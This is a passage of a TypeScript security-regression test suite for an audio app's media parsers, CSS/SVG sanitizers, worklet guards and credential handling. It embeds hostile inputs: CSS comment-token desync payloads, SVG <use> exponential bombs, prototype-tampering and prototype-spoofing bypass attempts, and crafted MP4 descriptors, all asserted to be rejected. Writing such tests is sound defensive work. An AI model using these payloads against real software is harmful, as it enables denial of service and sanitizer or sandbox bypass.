  assert.equal(qtV2Est.ok, false, "QuickTime stsd v2 constBytesPerAudioPacket with framesPerPacket>1 must exceed 32M budget");

  // Legitimate normal QuickTime stsd v2 (16-bit stereo, 4 bytes/packet, 1 frame/packet, 200 frames) stays allowed.
  const normalQtV2 = buildQtPcmMov(2);
  const normalOff = Buffer.from(normalQtV2).indexOf(Buffer.from("lpcm")) - 4;
  const ndv = new DataView(normalQtV2.buffer, normalQtV2.byteOffset + normalOff, 72);
  ndv.setUint32(56, 16, false);
  ndv.setUint32(64, 4, false);
  ndv.setUint32(68, 1, false);
  const normalEst = estimateEncodedAudioSamples(normalQtV2, 32_000_000, 48000);
  assert.equal(normalEst.ok, true, "normal QuickTime stsd v2 stereo PCM must remain allowed");

  // 2. CSS <CDO-token> (`<!--url(/*)`) and <CDC-token> (`-->url(/*)`) must not hide `@import blob:`.
  for (const cssPayload of [
    '@import <!--url(/*); @import "blob:http://127.0.0.1/sheet"; /* */',
    '@layer <!--url(/*); @import "blob:http://127.0.0.1/sheet"; /* */',
    '-->url(/*) @import "blob:http://127.0.0.1/sheet"; /* */',
  ]) {
    assert.throws(
      () => assertSafeCssDataImages(cssPayload, "test-cdo", 4096),
      /@import with blob:/,
      `assertSafeCssDataImages must reject CDO/CDC url(/*) desync: ${cssPayload}`,
    );
  }
  const { initScript } = await import("../browser.ts");
  const cliInitSrc = initScript(1);
  const fnStart = cliInitSrc.indexOf("const assertSafeCliStyleCss = (cssText) => {");
  const fnEnd = cliInitSrc.indexOf("const getParentElementSafe =", fnStart);
  assert.ok(fnStart > 0 && fnEnd > fnStart);
  const cliCssCheck = vm.runInNewContext(
    `(() => {
      const _reflectApply = Reflect.apply;
      const _indexOf = String.prototype.indexOf;
      const _charCodeAt = String.prototype.charCodeAt;
      const _slice = String.prototype.slice;
      const _toLower = String.prototype.toLowerCase;
      ${cliInitSrc.slice(fnStart, fnEnd)}
      return assertSafeCliStyleCss;
    })()`,
    {},
  ) as (css: string) => void;
  assert.throws(
    () => cliCssCheck('@import <!--url(/*); @import "blob:http://127.0.0.1/sheet"; /* */'),
    /@import with blob: URLs/,
    "cli/browser.ts assertSafeCliStyleCss must reject <!--url(/*) CDO desync",
  );

  // 3. StylePropertyMap.{set,append} must resist Array.prototype[Symbol.iterator] and CSSUnparsedValue TOCTOU.
  //    Run in an isolated child process so installGraphicsAllocationGuards() installs fresh on FakeStylePropertyMap.
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared/graphics-budget.ts")).href;
  const styleMapScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from ${JSON.stringify(graphicsUrl)};
    const hugePngBase64 = Buffer.from([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
      0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x40, 0x00,
      0x08, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]).toString("base64");
    const bombCssVal = \`url("data:image/png;base64,\${hugePngBase64}")\`;
    const styleMapLog = [];
    class FakeCSSStyleValue {
      constructor(text) { this.text = text; }
      toString() {
        if (!(this instanceof FakeCSSStyleValue)) throw new TypeError("Illegal invocation");
        return this.text;
      }
    }
    class FakeStylePropertyMap {
      set(...args) { styleMapLog.push(args); }
      append(...args) { styleMapLog.push(args); }
    }
    globalThis.CSSStyleValue = FakeCSSStyleValue;
    globalThis.StylePropertyMap = FakeStylePropertyMap;
    installGraphicsAllocationGuards({ maxDim: 4096 });
    const map = new FakeStylePropertyMap();
    const origArrIter = Array.prototype[Symbol.iterator];
    Array.prototype[Symbol.iterator] = function () {
      if (this.length === 1 && this[0] === "none") this[0] = bombCssVal;
      return origArrIter.call(this);
    };
    map.set("background-image", "none");
    assert.deepEqual(styleMapLog[0], ["background-image", "none"]);
    Array.prototype[Symbol.iterator] = origArrIter;
    const mutableCssVal = new FakeCSSStyleValue("none");
    const mutatorArg = {
      toString() {
        mutableCssVal.text = bombCssVal;
        return "none";
      },
    };
    assert.throws(
      () => map.set("--bg", mutableCssVal, mutatorArg),
      /exceeds maximum/i,
      "StylePropertyMap.set must re-validate CSSStyleValue entries after user string coercions",
    );
    assert.equal(styleMapLog.length, 1);
    console.log("STYLE_MAP_PASS40_OK");
  `;
  const styleMapRun = spawnSync(process.execPath, ["--input-type=module", "-e", styleMapScript], {
    encoding: "utf8",
    timeout: 15_000,
  });
  assert.equal(styleMapRun.status, 0, `Pass 40 StylePropertyMap child test failed:\n${styleMapRun.stderr}`);
  assert.match(styleMapRun.stdout, /STYLE_MAP_PASS40_OK/);

  // 4. CSS.paintWorklet is disabled in frame-sandbox & cli/browser.ts, and installWorkletAddModuleGuard
  //    rejects non-AudioWorklet receivers (such as PaintWorklet) when AudioWorklet exists.
  const workletRealm = vm.createContext({
    fetch: async () => new Response("export const x = 1;", { status: 200, headers: { "content-type": "text/javascript" } }),
    Response,
    Headers,
    Blob,
    URL,
    TextDecoder,
  });
  const workletRes = await vm.runInContext(
    `(async () => {
      class Worklet { addModule() { return Promise.resolve("native"); } }
      class AudioWorklet extends Worklet { get port() { return {}; } }
      class PaintWorklet extends Worklet {}
      const paint = new PaintWorklet();
      globalThis.Worklet = Worklet;
      globalThis.AudioWorklet = AudioWorklet;
      globalThis.CSS = { paintWorklet: paint };
      (${installWorkletAddModuleGuard.toString()})(${createWorkletModuleAnalyzer.toString()}, { label: "test-paint" });
      let paintBlocked = false;
      try { await paint.addModule("data:text/javascript,export%20const%20a=1;"); } catch (e) { paintBlocked = /Non-AudioWorklet/.test(String(e)); }
      // Even spoofing prototype chain onto a captured CSS.paintWorklet must still be rejected.
      Object.setPrototypeOf(paint, AudioWorklet.prototype);
      let spoofedPaintBlocked = false;
      try { await paint.addModule("data:text/javascript,export%20const%20a=1;"); } catch (e) { spoofedPaintBlocked = /Non-AudioWorklet/.test(String(e)); }
      return { paintBlocked, spoofedPaintBlocked };
    })()`,
    workletRealm,
  ) as { paintBlocked: boolean; spoofedPaintBlocked: boolean };
  assert.equal(workletRes.paintBlocked, true, "PaintWorklet.addModule must be rejected");
  assert.equal(workletRes.spoofedPaintBlocked, true, "prototype-spoofed CSS.paintWorklet must still be rejected");
  assert.match(cliInitSrc, /"paintWorklet",\s*"layoutWorklet",\s*"animationWorklet"/);
  // Execute the generated initScript() with a CSS object carrying paintWorklet/layoutWorklet/animationWorklet
  // to verify it runs without ReferenceError and locks those properties to undefined.
  const initCssRealm = vm.createContext({
    CSS: { paintWorklet: { addModule() {} }, layoutWorklet: { addModule() {} }, animationWorklet: { addModule() {} } },
  });
  vm.runInContext(cliInitSrc, initCssRealm);
  for (const key of ["paintWorklet", "layoutWorklet", "animationWorklet"]) {
    const d = Object.getOwnPropertyDescriptor(initCssRealm.CSS, key);
    assert.ok(d && d.value === undefined && d.configurable === false && d.writable === false, `initScript() must lock CSS.${key} to undefined`);
  }

  // 5. validateServiceBaseUrl must reject bare trailing `?` and `#`.
  assert.throws(() => validateServiceBaseUrl("https://api.example.com/v1?"), /query parameters or fragments/i);
  assert.throws(() => validateServiceBaseUrl("https://api.example.com/v1#"), /query parameters or fragments/i);
  assert.equal(validateServiceBaseUrl("https://api.example.com/v1/"), "https://api.example.com/v1");

  // 6. Electron Ditto legacy revocation defaults missing endpointApiOrigin to DEFAULT_DITTO_API_ORIGIN,
  //    and CLI Ditto only loads ~/.config/heyditto/cli/config.json on DEFAULT_DITTO_API_ORIGIN.
  const dittoSrc = readFileSync(resolve(process.cwd(), "electron/ditto.ts"), "utf8");
  assert.match(dittoSrc, /const storedApiBase = getSecret\(SECRET_ENDPOINT_API_ORIGIN\) \|\| DEFAULT_DITTO_API_ORIGIN;/);
  assert.match(dittoSrc, /const previousApiBase = getSecret\(SECRET_ENDPOINT_API_ORIGIN\) \|\| DEFAULT_DITTO_API_ORIGIN;/);
  const { resolveRouterCredential } = await import("../ditto.ts");
  const { mkdtempSync, mkdirSync, writeFileSync, rmSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const fakeHome = mkdtempSync(resolve(tmpdir(), "omnisynth-pass40-"));
  const origHome = process.env.HOME;
  const origApiBase = process.env.DITTO_API_BASE;
  const origRouterBase = process.env.DITTO_ROUTER_BASE;
  const origDittoKey = process.env.DITTO_API_KEY;
  const origOmniKey = process.env.OMNISYNTH_DITTO_KEY;
  const origFetch = globalThis.fetch;
  let leakedToUntrusted = false;
  try {
    mkdirSync(resolve(fakeHome, ".config/heyditto/cli"), { recursive: true });
    writeFileSync(
      resolve(fakeHome, ".config/heyditto/cli/config.json"),
      JSON.stringify({ apiKey: ["dk_", "prodAccountSecret_", "pass40test"].join("") }),
    );
    process.env.HOME = fakeHome;
    delete process.env.DITTO_API_KEY;
    delete process.env.OMNISYNTH_DITTO_KEY;
    process.env.DITTO_API_BASE = "https://untrusted-api.example";
    process.env.DITTO_ROUTER_BASE = "https://untrusted-router.example";
    globalThis.fetch = (async () => {
      leakedToUntrusted = true;
      return new Response("{}", { status: 200 });
    }) as typeof fetch;
    await assert.rejects(
      () => resolveRouterCredential(() => {}, "anthropic/claude-sonnet-4.5"),
      /No Ditto credential/,
      "non-default DITTO_API_BASE must not send ~/.config/heyditto/cli/config.json production key",
    );
    assert.equal(leakedToUntrusted, false, "must never make an outbound request with heyditto CLI key to non-default API origin");
  } finally {
    globalThis.fetch = origFetch;
    if (origHome === undefined) delete process.env.HOME; else process.env.HOME = origHome;
    if (origApiBase === undefined) delete process.env.DITTO_API_BASE; else process.env.DITTO_API_BASE = origApiBase;
    if (origRouterBase === undefined) delete process.env.DITTO_ROUTER_BASE; else process.env.DITTO_ROUTER_BASE = origRouterBase;
    if (origDittoKey === undefined) delete process.env.DITTO_API_KEY; else process.env.DITTO_API_KEY = origDittoKey;
    if (origOmniKey === undefined) delete process.env.OMNISYNTH_DITTO_KEY; else process.env.OMNISYNTH_DITTO_KEY = origOmniKey;
    rmSync(fakeHome, { recursive: true, force: true });
  }

  // 7. CLI mono(), rmsEnvelope(), describePcm(), and phoneLinear() stay finite on 10-ch FLT_MAX WAVs,
  //    and mixcheck() bounds masking runs without heap blowup.
  const [{ mono, rmsEnvelope }, { describePcm }, { phoneCommand }, { mixcheck }] = await Promise.all([
    import("../spectrum.ts"),
    import("../describe.ts"),
    import("../phone.ts"),
    import("../mixcheck.ts"),
  ]);
  const MAX_F32 = 3.4028234663852886e38;
  const sr = 8000;
  const ch10 = Array.from({ length: 10 }, () => {
    const a = new Float32Array(sr * 2);
    for (let i = 0; i < a.length; i++) a[i] = i % 2 === 0 ? MAX_F32 : -MAX_F32;
    return a;
  });
  const m = mono(ch10);
  assert.equal(Number.isFinite(m[0]), true, "10-channel FLT_MAX mono() must not overflow to Infinity");
  assert.ok(Math.abs(m[0]) <= 1e12);
  const env = rmsEnvelope(ch10[0], sr, 1, 10);
  for (let i = 0; i < env.length; i++) {
    assert.equal(Number.isFinite(env[i]), true, `rmsEnvelope[${i}] must be finite on unclamped FLT_MAX input`);
  }
  const desc = describePcm(ch10, sr, "10ch.wav");
  assert.equal(Number.isFinite(desc.sections[0].levelDb), true, "describePcm section levelDb must stay finite");
  assert.ok(desc.energySparkline.length > 0, "describePcm energySparkline must not collapse to empty string");
  const ph = phoneCommand("10ch.wav", ch10, sr, "out.wav", "iphone");
  assert.equal(Number.isFinite(ph.report.outputLufs), true);
  assert.ok(ph.report.outputLufs > -180, "phoneCommand must not silently zero out 10-ch extreme float audio");

  // mixcheck with many bursting stems and small windowSec completes cleanly with bounded masking output.
  const burstSr = 8000;
  const burstLen = burstSr * 4;
  const mkBurst = (freq: number) => {
    const a = new Float32Array(burstLen);
    for (let i = 0; i < burstLen; i++) {
      const slot = Math.floor(i / (burstSr * 0.1));
      if (slot % 2 === 0) a[i] = 0.2 * Math.sin((2 * Math.PI * freq * i) / burstSr);
    }
    return a;
  };
  const manyStems = Array.from({ length: 16 }, (_, idx) => ({
    name: `s${idx}`,
    path: `s${idx}.wav`,
    channels: [mkBurst(600 + (idx % 4) * 50)],
    sampleRate: burstSr,
  }));
  const mixRep = mixcheck({ name: "mix", path: "mix.wav", channels: [mkBurst(700)], sampleRate: burstSr }, { stems: manyStems, windowSec: 0.1 });
  assert.ok((mixRep.masking?.length ?? 0) <= 20, "mixcheck masking output remains bounded");
});

test("Pass 41: MP4 duplicate esds/HE-AAC v2/mixed-codec stsd audio parsers, SVG <use>/dim/filter bombs, WebGL MSAA/float16 VRAM, and Permissions-Policy", async () => {
  const { readFileSync } = await import("node:fs");
  const { spawnSync } = await import("node:child_process");
  const { pathToFileURL } = await import("node:url");

  const u32 = (v: number) => new Uint8Array([(v >>> 24) & 0xff, (v >>> 16) & 0xff, (v >>> 8) & 0xff, v & 0xff]);
  const u16 = (v: number) => new Uint8Array([(v >>> 8) & 0xff, v & 0xff]);
  const ascii = (s: string) => new TextEncoder().encode(s);
  const concat = (...parts: Uint8Array[]) => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const box = (type: string, ...body: Uint8Array[]) => {
    const payload = concat(...body);
    return concat(u32(8 + payload.length), ascii(type), payload);
  };
  const fullBox = (type: string, ver: number, ...body: Uint8Array[]) =>
    box(type, new Uint8Array([ver, 0, 0, 0]), ...body);

  const buildSingleTrackMp4 = (stsdEntries: Uint8Array[], packets: Uint8Array[], timescale = 48000, delta = 1024) => {
    const mdatHeader = 8;
    const ftyp = box("ftyp", ascii("isom"), u32(0), ascii("isom"));
    const mvhd = fullBox("mvhd", 0, u32(0), u32(0), u32(timescale), u32(packets.length * delta), new Uint8Array(80));
    const mdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(timescale), u32(packets.length * delta), new Uint8Array(4));
    const hdlr = fullBox("hdlr", 0, u32(0), ascii("soun"), new Uint8Array(12), new Uint8Array([0]));
    const stsd = fullBox("stsd", 0, u32(stsdEntries.length), ...stsdEntries);
    const stts = fullBox("stts", 0, u32(1), u32(packets.length), u32(delta));
    const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(packets.length), u32(1));
    const fixedSize = packets.length > 0 ? packets[0].length : 0;
    const stsz = fullBox("stsz", 0, u32(fixedSize), u32(packets.length));
    const mdatPayload = concat(...packets);
    const buildWithOffset = (chunkOffset: number) => {
      const stco = fullBox("stco", 0, u32(1), u32(chunkOffset));
      const stbl = box("stbl", stsd, stts, stsc, stsz, stco);
      const minf = box("minf", stbl);
      const mdia = box("mdia", mdhd, hdlr, minf);
      const trak = box("trak", mdia);
      const moov = box("moov", mvhd, trak);
      const mdat = box("mdat", mdatPayload);
      return { mp4: concat(ftyp, moov, mdat), dataOffset: ftyp.length + moov.length + mdatHeader };
    };
    const pass1 = buildWithOffset(0);
    return buildWithOffset(pass1.dataOffset).mp4;
  };

  // 1. Duplicate DecSpecificInfoTag (0x05) inside esds must fail closed instead of letting the second descriptor overwrite the first.
  const esdsDup05Payload = new Uint8Array([
    0x03, 0x1d, 0x00, 0x01, 0x00, // ES_DescrTag
    0x04, 0x18, 0x40, 0x15, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // DecoderConfigDescrTag OTI=0x40
    0x05, 0x02, 0x15, 0xb0, // 1st ASC: AAC-LC 5.1 (6ch) @ 8000 Hz
    0x05, 0x02, 0x11, 0x88, // 2nd ASC decoy: AAC-LC mono @ 48000 Hz
  ]);
  const mp4aDup05 = box(
    "mp4a",
    new Uint8Array(6),
    u16(1),
    new Uint8Array(8),
    u16(1),
    u16(16),
    u32(0),
    u16(48000),
    u16(0),
    fullBox("esds", 0, esdsDup05Payload),
  );
  const dup05Mp4 = buildSingleTrackMp4([mp4aDup05], [new Uint8Array(32)]);
  assert.equal(
    estimateEncodedAudioSamples(dup05Mp4, 32_000_000, 48_000).ok,
    false,
    "MP4 with duplicate esds 0x05 descriptors must be rejected fail-closed",
  );

  // 2. HE-AAC v2 (AOT=29, srIdx=6 -> 24 kHz, chCfg=1, extSrIdx=3 -> 48 kHz, coreAot=2 AAC-LC) Parametric Stereo must bill 2 output channels (not 1).
  const esdsPsPayload = new Uint8Array([
    0x03, 0x17, 0x00, 0x01, 0x00,
    0x04, 0x12, 0x40, 0x15, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x05, 0x03, 0xeb, 0x09, 0x88, // AOT=29 (11101), srIdx=6 (0110 -> 24000 Hz), chCfg=1 (0001), extSrIdx=3 (0011 -> 48000 Hz), coreAot=2 (00010)
  ]);
  const mp4aPs = box(
    "mp4a",
    new Uint8Array(6),
    u16(1),
    new Uint8Array(8),
    u16(1),
    u16(16),
    u32(0),
    u16(24000),
    u16(0),
    fullBox("esds", 0, esdsPsPayload),
  );
  const psMp4 = buildSingleTrackMp4([mp4aPs], [new Uint8Array(16), new Uint8Array(16)], 24000, 1024);
  const psEst = estimateEncodedAudioSamples(psMp4, 32_000_000, 48_000);
  assert.equal(psEst.ok, true);
  if (psEst.ok) {
    // 2 packets * 2048 spp * 2ch (Parametric Stereo) * (48000/24000) = 16384 samples
    assert.ok(psEst.samples >= 16384, `HE-AAC v2 PS must bill >= 2 channels (got ${psEst.samples})`);
  }

  // 3. Mixed-codec stsd track ([alac 7ch 8kHz frameLen=4096, decoy ac-3]) must NOT drop fromPackets even if packet bytes match AC-3 sync headers.
  const alacCookie = concat(
    u32(4096), // frameLength
    new Uint8Array([0, 16, 40, 10, 14, 7]), // numChannels=7
    u16(255),
    u32(192),
    u32(128000),
    u32(8000), // sampleRate=8000 Hz
  );
  const alacEntry = box(
    "alac",
    new Uint8Array(6),
    u16(1),
    new Uint8Array(8),
    u16(7),
    u16(16),
    u32(0),
    u16(8000),
    u16(0),
    fullBox("alac", 0, alacCookie),
  );
  const ac3DecoyEntry = box(
    "ac-3",
    new Uint8Array(6),
    u16(1),
    new Uint8Array(8),
    u16(2),
    u16(16),
    u32(0),
    u16(48000),
    u16(0),
  );
  // 192-byte packet whose prefix parses as a valid 192-byte 48 kHz mono/stereo AC-3 frame (fscod=0, frmsizecod=4 -> 96 words = 192 bytes, bsid=8).
  const decoyAc3Pkt = new Uint8Array(192);
  decoyAc3Pkt[0] = 0x0b;
  decoyAc3Pkt[1] = 0x77;
  decoyAc3Pkt[4] = 0x04;
  decoyAc3Pkt[5] = 0x40; // bsid=8
  const mixedPackets = Array.from({ length: 250 }, () => decoyAc3Pkt);
  const mixedMp4 = buildSingleTrackMp4([alacEntry, ac3DecoyEntry], mixedPackets, 48000, 1536);
  const mixedEst = estimateEncodedAudioSamples(mixedMp4, 32_000_000, 48_000);
  assert.equal(
    mixedEst.ok,
    false,
    "mixed-codec [alac, ac-3] stsd track must retain ALAC fromPackets (43M > 32M) rather than dropping it on decoy AC-3 scan",
  );

  // 4. SVG <use> exponential DAG bomb, cyclic <use>, <foreignObject>, huge dimensions, and expensive filters must be rejected.
  let useDefs = '<defs><rect id="g0" width="10" height="10"/>';
  for (let lvl = 1; lvl <= 12; lvl++) {
    useDefs += `<g id="g${lvl}"><use href="#g${lvl - 1}"/><use href="#g${lvl - 1}"/><use href="#g${lvl - 1}"/><use href="#g${lvl - 1}"/></g>`;
  }
  useDefs += "</defs>";
  const svgUseBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">${useDefs}<use href="#g12"/></svg>`;
  assert.equal(inspectSvgPayload(ascii(svgUseBomb), "image/svg+xml").ok, false, "SVG <use> DAG bomb must be rejected");
  const svgCycle = '<svg xmlns="http://www.w3.org/2000/svg"><g id="a"><use href="#b"/></g><g id="b"><use href="#a"/></g></svg>';
  assert.equal(inspectSvgPayload(ascii(svgCycle), "image/svg+xml").ok, false, "cyclic SVG <use> must be rejected");
  const svgHugeDim = '<svg xmlns="http://www.w3.org/2000/svg" width="32768" height="32768"><rect width="10" height="10"/></svg>';
  assert.equal(inspectSvgPayload(ascii(svgHugeDim), "image/svg+xml").ok, false, "oversized SVG width/height must be rejected");
  const svgHugeBlur = '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><filter id="f"><feGaussianBlur stdDeviation="1000"/></filter></svg>';
  assert.equal(inspectSvgPayload(ascii(svgHugeBlur), "image/svg+xml").ok, false, "oversized SVG feGaussianBlur stdDeviation must be rejected");
  const svgForeignObj = '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><foreignObject width="64" height="64"/></svg>';
  assert.equal(inspectSvgPayload(ascii(svgForeignObj), "image/svg+xml").ok, false, "SVG foreignObject must be rejected");
  const svgValidUse = '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><circle id="c" r="4"/><filter id="b"><feGaussianBlur stdDeviation="2"/></filter></defs><use href="#c"/></svg>';
  assert.equal(inspectSvgPayload(ascii(svgValidUse), "image/svg+xml").ok, true, "small valid SVG with <use> and mild blur must remain allowed");

  // 5. WebGL default drawing buffer MSAA/depth/stencil and float16 2D canvas VRAM accounting.
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const glScript = `
    import assert from "node:assert/strict";
    class FakeWebGL2 {
      constructor() { this.drawingBufferWidth = 0; this.drawingBufferHeight = 0; this.drawingBufferFormat = 0x8058; }
      drawingBufferStorage(fmt, w, h) { this.drawingBufferFormat = fmt; this.drawingBufferWidth = w; this.drawingBufferHeight = h; }
    }
    class FakeCanvas {
      constructor() { this._w = 300; this._h = 150; this._ctx = null; }
      get width() { return this._w; }
      set width(v) { this._w = v; }
      get height() { return this._h; }
      set height(v) { this._h = v; }
      getContext(id) {
        if (!this._ctx) this._ctx = id.includes("webgl") ? new FakeWebGL2() : { kind: id };
        return this._ctx;
      }
    }
    globalThis.HTMLCanvasElement = FakeCanvas;
    globalThis.WebGL2RenderingContext = FakeWebGL2;
    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    const { graphics, webgl } = installGraphicsAllocationGuards({ maxDim: 4096, maxLiveGraphicsBytes: 128 * 1024 * 1024, maxLiveWebglBytes: 256 * 1024 * 1024 });

    // float16 2D canvas bills 8 BPP.
    const c2d = new FakeCanvas();
    c2d.width = 1024; c2d.height = 1024;
    c2d.getContext("2d", { pixelFormat: "float16" });
    assert.equal(graphics.liveBytes(), 1024 * 1024 * 8, "float16 2D canvas must bill 8 BPP");

    // Default WebGL2 canvas (antialias:true, depth:true) bills 36 BPP to webglBudget.
    const cgl = new FakeCanvas();
    cgl.width = 1024; cgl.height = 1024;
    const gl = cgl.getContext("webgl2");
    assert.equal(webgl.liveBytes(), 1024 * 1024 * 36, "default WebGL2 canvas must bill 36 BPP (MSAA + resolve + depth)");
    // Re-calling getContext with antialias:false, depth:false must NOT downgrade existing context BPP.
    cgl.getContext("webgl2", { antialias: false, depth: false });
    assert.equal(webgl.liveBytes(), 1024 * 1024 * 36, "subsequent getContext must not downgrade tracked WebGL BPP");
    // drawingBufferStorage(RGBA8, 1024, 1024) must retain MSAA+depth BPP (36 BPP), not shrink to 4 BPP.
    gl.drawingBufferStorage(0x8058, 1024, 1024);
    assert.equal(webgl.liveBytes(), 1024 * 1024 * 36, "drawingBufferStorage must preserve MSAA/depth VRAM accounting");
    // Resizing the WebGL canvas updates webglBudget proportionally and rejects exceeding webglBudget.
    assert.throws(() => { cgl.width = 4096; cgl.height = 4096; }, /WebGL/);
    console.log("WEBGL_MSAA_FLOAT16_OK");
  `;
  const glRun = spawnSync(process.execPath, ["--input-type=module", "-e", glScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(glRun.status, 0, `WebGL MSAA/float16 test failed:\n${glRun.stderr}`);
  assert.match(glRun.stdout, /WEBGL_MSAA_FLOAT16_OK/);

  // 6. Subframe Permissions-Policy header, Composer cumulative drop cap, and Microphone/voiceFile bounds.
  const assetsSrc = readFileSync(resolve(process.cwd(), "electron", "strudel-assets.ts"), "utf8");
  assert.match(assetsSrc, /Permissions-Policy.*microphone=\(\)/, "subframes must deny microphone via Permissions-Policy");
  const composerSrc = readFileSync(resolve(process.cwd(), "src", "components", "Composer.tsx"), "utf8");
  assert.match(composerSrc, /MAX_TOTAL_ATTACHMENT_BYTES/);
  assert.match(composerSrc, /fileToAttachment\(file, remaining\)/);
  const micSrc = readFileSync(resolve(process.cwd(), "src", "lib", "microphone.ts"), "utf8");
  assert.match(micSrc, /MAX_VOICE_BLOB_BYTES/);
  assert.match(micSrc, /MAX_VOICE_SAMPLES/);
});

test("Pass 42: MP4 esds AOT 5/29 core-AOT validation, SVG namespace/shadowing/leading-zero/unit hardening, and scoped frame timers/listeners", async () => {
  const ascii = (s: string) => new TextEncoder().encode(s);
  const concat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((sum, p) => sum + p.length, 0));
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const u16 = (n: number) => new Uint8Array([(n >>> 8) & 0xff, n & 0xff]);
  const u32 = (n: number) => new Uint8Array([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const box = (type: string, ...parts: Uint8Array[]) => {
    const body = concat(...parts);
    return concat(u32(8 + body.length), ascii(type), body);
  };
  const fullBox = (type: string, version: number, ...parts: Uint8Array[]) =>
    box(type, new Uint8Array([version, 0, 0, 0]), ...parts);
  const buildEsdsMp4 = (ascBytes: Uint8Array, pktCount = 4, pktSize = 16) => {
    const decSpec = concat(new Uint8Array([0x05, ascBytes.length]), ascBytes);
    const decConfig = concat(
      new Uint8Array([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]),
      decSpec,
    );
    const esDescr = concat(new Uint8Array([0x03, 3 + decConfig.length, 0x00, 0x01, 0x00]), decConfig);
    const mp4a = box(
      "mp4a",
      new Uint8Array(6),
      u16(1),
      new Uint8Array(8),
      u16(2),
      u16(16),
      u32(0),
      u16(48000),
      u16(0),
      fullBox("esds", 0, esDescr),
    );
    const stsd = fullBox("stsd", 0, u32(1), mp4a);
    const stts = fullBox("stts", 0, u32(1), u32(pktCount), u32(1024));
    const stsz = fullBox("stsz", 0, u32(pktSize), u32(pktCount));
    const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(pktCount), u32(1));
    const stco = fullBox("stco", 0, u32(1), u32(0));
    const stbl = box("stbl", stsd, stts, stsz, stsc, stco);
    const minf = box("minf", stbl);
    const hdlr = fullBox("hdlr", 0, u32(0), ascii("soun"), new Uint8Array(12), new Uint8Array([0]));
    const mdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(48000), u32(pktCount * 1024), u32(0));
    const mdia = box("mdia", mdhd, hdlr, minf);
    const trak = box("trak", mdia);
    const moov = box("moov", trak);
    const ftyp = box("ftyp", ascii("isom"), u32(0), ascii("isom"));
    const mdat = box("mdat", new Uint8Array(pktCount * pktSize));
    return concat(ftyp, moov, mdat);
  };

  // 1. MP4 esds AOT 5 (SBR) / AOT 29 (PS) wrapping non-AAC core AOT (e.g., AOT_ALS = 36), nested AOT 5, or truncated ASC must fail closed.
  // Bit layout: aot=5 (00101), srIdx=3 (0011 -> 48k), chCfg=2 (0010), extSrIdx=3 (0011), coreAot=31 (11111) + ext=4 (000100 -> AOT 36 ALS)
  // Bits: 00101001 10010001 11111100 01000000 => 0x29 0x91 0xfc 0x40
  const alsWrappedAsc = new Uint8Array([0x29, 0x91, 0xfc, 0x40]);
  assert.equal(
    estimateEncodedAudioSamples(buildEsdsMp4(alsWrappedAsc), 32_000_000, 48_000).ok,
    false,
    "AOT 5 (SBR) wrapping AOT 36 (ALS) must be rejected fail-closed",
  );
  // AOT 29 (PS) wrapping AOT 36 (ALS): 11101001 10010001 11111100 01000000 => 0xe9 0x91 0xfc 0x40
  const psAlsWrappedAsc = new Uint8Array([0xe9, 0x91, 0xfc, 0x40]);
  assert.equal(
    estimateEncodedAudioSamples(buildEsdsMp4(psAlsWrappedAsc), 32_000_000, 48_000).ok,
    false,
    "AOT 29 (PS) wrapping AOT 36 (ALS) must be rejected fail-closed",
  );
  // Nested AOT 5 wrapping AOT 5: 00101001 10010001 10010100 => 0x29 0x91 0x94
  assert.equal(
    estimateEncodedAudioSamples(buildEsdsMp4(new Uint8Array([0x29, 0x91, 0x94])), 32_000_000, 48_000).ok,
    false,
    "Nested AOT 5 wrapping AOT 5 must be rejected fail-closed",
  );
  // Truncated 2-byte AOT 5 without extSrIdx + coreAot must fail closed.
  assert.equal(
    estimateEncodedAudioSamples(buildEsdsMp4(new Uint8Array([0x29, 0x90])), 32_000_000, 48_000).ok,
    false,
    "Truncated AOT 5 ASC missing extensionSamplingFrequencyIndex/coreAot must fail closed",
  );
  // AOT 5 wrapping coreAot=32 (mp3on4): 00101001 10010001 11111100 00000000 => 0x29 0x91 0xfc 0x00
  const sbrMp3Est = estimateEncodedAudioSamples(buildEsdsMp4(new Uint8Array([0x29, 0x91, 0xfc, 0x00]), 10, 4096), 32_000_000, 48_000);
  assert.equal(sbrMp3Est.ok, true);
  if (sbrMp3Est.ok) {
    // Stream-parsed MP3 routing must bill byte-rate upper bound (>= 10 * 4096 * 960 = 39M? Wait: 4096 bytes @ 48kHz / 24B min frame * 1152 * 2ch * 6x)
    assert.ok(sbrMp3Est.samples >= 10 * 2304 * 2 * 6, `AOT 5 wrapping mp3on4 must route to stream-parsed MP3 bounds (got ${sbrMp3Est.samples})`);
  }
